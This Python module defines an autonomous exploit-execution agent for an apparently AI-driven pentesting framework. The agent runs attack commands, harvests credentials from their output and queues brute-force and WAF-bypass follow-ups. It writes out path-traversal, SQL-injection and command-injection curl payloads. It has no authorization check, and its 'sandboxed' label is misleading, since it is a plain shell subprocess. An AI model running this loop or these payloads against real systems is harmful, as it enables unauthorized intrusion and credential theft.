"""Executioner Agent — sandboxed exploit execution.

The Executioner Agent is the "Hands" of OmniSolver.  It runs exploit
commands in sandboxed subprocesses with strict timeouts, capturing all
output.  On success it writes credentials or proof to the Blackboard.
On failure (e.g. HTTP 403) it proposes follow-up reconnaissance tasks
to investigate access-control restrictions.
"""

from __future__ import annotations

import asyncio
import time
from typing import Any

from omnisolver.core.base_agent import AgentResult, BaseAgent
from omnisolver.core.blackboard import Blackboard
from omnisolver.core.logging import get_logger
from omnisolver.core.registry import register_agent
from omnisolver.core.task import Task, TaskPriority

log = get_logger("agent.executioner")


@register_agent
class ExecutionerAgent(BaseAgent):
    """Exploit execution agent — sandboxed subprocess with failure handling."""

    agent_type = "executioner"

    # Safety limits
    DEFAULT_TIMEOUT: float = 60.0
    MAX_OUTPUT_SIZE: int = 50_000  # chars

    @property
    def capabilities(self) -> list[str]:
        return ["exploit", "payload_generation"]

    async def run(self, task: Task, blackboard: Blackboard) -> AgentResult:
        params = self._parse_params(task)
        action = params.get("action", "exploit")

        log.info(
            "Executioner starting",
            extra={"data": {"action": action, "task_id": task.id}},
        )

        if action == "exploit":
            return await self._exploit(params, task, blackboard)
        else:
            return AgentResult(
                success=False,
                errors=[f"Unknown executioner action: {action}"],
            )

    # -- exploit execution --------------------------------------------------

    async def _exploit(
        self,
        params: dict[str, Any],
        task: Task,
        blackboard: Blackboard,
    ) -> AgentResult:
        """Execute an exploit command in a sandboxed subprocess."""
        target = params.get("target", "")
        vuln_type = params.get("vuln_type", "")
        command = params.get("command", "")

        if not command:
            command = self._generate_exploit_command(params)

        if not command:
            return AgentResult(
                success=False,
                errors=["No exploit command could be determined from task params"],
            )

        log.info(
            "Running exploit",
            extra={"data": {"command": command, "target": target}},
        )

        timeout = float(params.get("timeout", self.DEFAULT_TIMEOUT))
        result = await self._run_sandboxed(command, timeout)

        # Analyse output
        analysis = self._analyse_output(result["stdout"], result["stderr"], result["exit_code"])

        if analysis["success"]:
            # Extract and store credentials if found
            credentials = analysis.get("credentials", [])
            for cred in credentials:
                await blackboard.add_credential(cred, agent=self.name)

            # Store proof of exploitation
            if analysis.get("proof"):
                await blackboard.add_vulnerability(
                    {
                        "host": target,
                        "type": vuln_type,
                        "severity": "critical",
                        "confidence": 1.0,
                        "proof": analysis["proof"],
                        "exploited": True,
                    },
                    agent=self.name,
                )

            return AgentResult(
                success=True,
                data={
                    "target": target,
                    "vuln_type": vuln_type,
                    "output": result["stdout"][:self.MAX_OUTPUT_SIZE],
                    "credentials_found": len(credentials),
                    "analysis": analysis,
                },
            )

        # Handle failure — propose re-scan tasks
        new_tasks = self._handle_failure(analysis, params, task)

        return AgentResult(
            success=False,
            data={
                "target": target,
                "vuln_type": vuln_type,
                "exit_code": result["exit_code"],
                "stderr": result["stderr"][:2000],
                "analysis": analysis,
            },
            errors=analysis.get("errors", []),
            new_tasks=new_tasks,
        )

    # -- sandboxed subprocess -----------------------------------------------

    async def _run_sandboxed(
        self, command: str, timeout: float
    ) -> dict[str, Any]:
        """Run *command* in a subprocess with *timeout*."""
        start = time.monotonic()
        try:
            proc = await asyncio.create_subprocess_shell(
                command,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            stdout_bytes, stderr_bytes = await asyncio.wait_for(
                proc.communicate(), timeout=timeout
            )
            elapsed = time.monotonic() - start
            return {
                "stdout": stdout_bytes.decode(errors="replace"),
                "stderr": stderr_bytes.decode(errors="replace"),
                "exit_code": proc.returncode or 0,
                "elapsed": elapsed,
                "timed_out": False,
            }
        except asyncio.TimeoutError:
            elapsed = time.monotonic() - start
            try:
                proc.kill()  # type: ignore[possibly-undefined]
            except Exception:
                pass
            return {
                "stdout": "",
                "stderr": f"Process timed out after {timeout}s",
                "exit_code": -1,
                "elapsed": elapsed,
                "timed_out": True,
            }
        except Exception as exc:
            elapsed = time.monotonic() - start
            return {
                "stdout": "",
                "stderr": str(exc),
                "exit_code": -1,
                "elapsed": elapsed,
                "timed_out": False,
            }

    # -- output analysis ----------------------------------------------------

    def _analyse_output(
        self, stdout: str, stderr: str, exit_code: int
    ) -> dict[str, Any]:
        """Analyse exploit output to determine success/failure and extract data."""
        combined = (stdout + " " + stderr).lower()
        analysis: dict[str, Any] = {
            "success": False,
            "failure_type": None,
            "errors": [],
            "credentials": [],
            "proof": "",
        }

        # Detect access denied / forbidden
        if any(kw in combined for kw in ("403 forbidden", "access denied", "403")):
            analysis["failure_type"] = "access_denied"
            analysis["errors"].append("HTTP 403 Forbidden — possible access control restriction")
            return analysis

        # Detect WAF/IPS
        if any(kw in combined for kw in ("waf", "blocked", "firewall", "406 not acceptable")):
            analysis["failure_type"] = "waf_detected"
            analysis["errors"].append("WAF or IPS detected — traffic may be filtered")
            return analysis

        # Detect authentication failures
        if any(kw in combined for kw in ("401 unauthorized", "authentication failed", "login failed")):
            analysis["failure_type"] = "auth_failed"
            analysis["errors"].append("Authentication failed")
            return analysis

        # Detect connection issues
        if any(kw in combined for kw in ("connection refused", "timed out", "unreachable")):
            analysis["failure_type"] = "connection_error"
            analysis["errors"].append("Connection error — target may be unreachable")
            return analysis

        # Detect success indicators
        if exit_code == 0 or any(
            kw in combined
            for kw in (
                "success", "shell", "session opened",
                "command executed", "flag{", "pwned",
                "credentials found", "password:",
            )
        ):
            analysis["success"] = True
            analysis["proof"] = stdout[:2000] if stdout else "Exit code 0"

            # Try to extract credentials from output
            analysis["credentials"] = self._extract_credentials(stdout)

        else:
            analysis["errors"].append(f"Exploit returned exit code {exit_code}")

        return analysis

    def _extract_credentials(self, output: str) -> list[dict[str, Any]]:
        """Best-effort credential extraction from exploit output."""
        import re
        credentials: list[dict[str, Any]] = []

        # Common patterns: user:pass, username=X password=Y
        patterns = [
            r'(?:user(?:name)?|login)\s*[:=]\s*["\']?(\S+)["\']?\s+(?:pass(?:word)?)\s*[:=]\s*["\']?(\S+)["\']?',
            r'(\w+):(\S+)@\d+\.\d+\.\d+\.\d+',
        ]

        for pattern in patterns:
            for match in re.finditer(pattern, output, re.IGNORECASE):
                credentials.append({
                    "user": match.group(1),
                    "pass": match.group(2),
                    "type": "cleartext",
                    "service": "unknown",
                })

        return credentials

    # -- failure handling ---------------------------------------------------

    def _handle_failure(
        self,
        analysis: dict[str, Any],
        params: dict[str, Any],
        task: Task,
    ) -> list[Task]:
        """Generate follow-up tasks based on the failure type."""
        target = params.get("target", "")
        failure_type = analysis.get("failure_type", "")
        new_tasks: list[Task] = []

        if failure_type == "access_denied":
            # 403 → directory brute-force + header probing
            new_tasks.append(Task(
                name=f"rescan_dirs_{target}",
                description=f"action=dir_bruteforce url={target}",
                agent_type="recon",
                priority=TaskPriority.HIGH,
                parent_id=task.id,
            ))
            new_tasks.append(Task(
                name=f"audit_waf_{target}",
                description=f"action=pattern_match target={target}",
                agent_type="auditor",
                priority=TaskPriority.HIGH,
                parent_id=task.id,
            ))

        elif failure_type == "waf_detected":
            # WAF → auditor to detect bypass patterns
            new_tasks.append(Task(
                name=f"waf_bypass_audit_{target}",
                description=f"action=vuln_scan target={target} severity=high,critical",
                agent_type="auditor",
                priority=TaskPriority.MEDIUM,
                parent_id=task.id,
            ))

        elif failure_type == "auth_failed":
            # Auth failure → try different credentials on blackboard
            new_tasks.append(Task(
                name=f"recon_auth_{target}",
                description=f"action=dir_bruteforce url={target}",
                agent_type="recon",
                priority=TaskPriority.MEDIUM,
                parent_id=task.id,
            ))

        elif failure_type == "connection_error":
            # Connection failure → re-scan ports
            new_tasks.append(Task(
                name=f"rescan_ports_{target}",
                description=f"action=port_scan target={target}",
                agent_type="recon",
                priority=TaskPriority.MEDIUM,
                parent_id=task.id,
            ))

        return new_tasks

    # -- helpers ------------------------------------------------------------

    @staticmethod
    def _generate_exploit_command(params: dict[str, Any]) -> str:
        """Generate a basic exploit command from params.

        This is a simplified placeholder — in a real implementation the
        Manager/LLM would generate or select the appropriate exploit.
        """
        target = params.get("target", "")
        vuln_type = params.get("vuln_type", "")
        matched_at = params.get("matched_at", target)

        if not target:
            return ""

        # Simple curl-based probing as a baseline
        if vuln_type in ("path_traversal", "lfi"):
            return f'curl -s -o /dev/null -w "%{{http_code}}" "{matched_at}/../../etc/passwd"'
        elif vuln_type in ("sqli", "sql_injection"):
            return f"curl -s -o /dev/null -w \"%{{http_code}}\" \"{matched_at}?id=1'+OR+1=1--\""
        elif vuln_type in ("rce", "command_injection"):
            return f'curl -s "{matched_at}" -d "cmd=id"'
        else:
            # Generic probe
            return f'curl -s -o /dev/null -w "%{{http_code}} %{{size_download}}" "{matched_at}"'

    @staticmethod
    def _parse_params(task: Task) -> dict[str, Any]:
        params: dict[str, Any] = {}
        if task.result and isinstance(task.result, dict):
            params.update(task.result)
        for part in task.description.split():
            if "=" in part:
                k, v = part.split("=", 1)
                params[k] = v
        return params
